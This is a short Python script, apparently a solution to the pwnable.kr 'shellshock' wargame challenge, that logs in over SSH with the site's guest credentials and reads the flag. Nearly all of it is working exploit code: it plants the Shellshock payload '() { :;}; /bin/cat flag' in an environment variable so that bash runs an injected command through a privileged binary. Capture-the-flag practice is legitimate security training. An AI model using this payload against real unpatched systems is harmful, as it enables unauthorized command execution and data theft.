from pwn import *


def main():
    server = ssh(user="shellshock", host="pwnable.kr",
                 port=2222, password="guest")
    if not server.connected():
        return

    # https://en.wikipedia.org/wiki/Shellshock_(software_bug)
    env_dict = {
        "x": "() { :;}; /bin/cat flag"
    }
    proc = server.process(executable="./shellshock", env=env_dict)

    lines = proc.recvall().strip().split(b"\n")
    flag = lines[-2]
    print(flag)

    server.close()


if __name__ == "__main__":
    main()
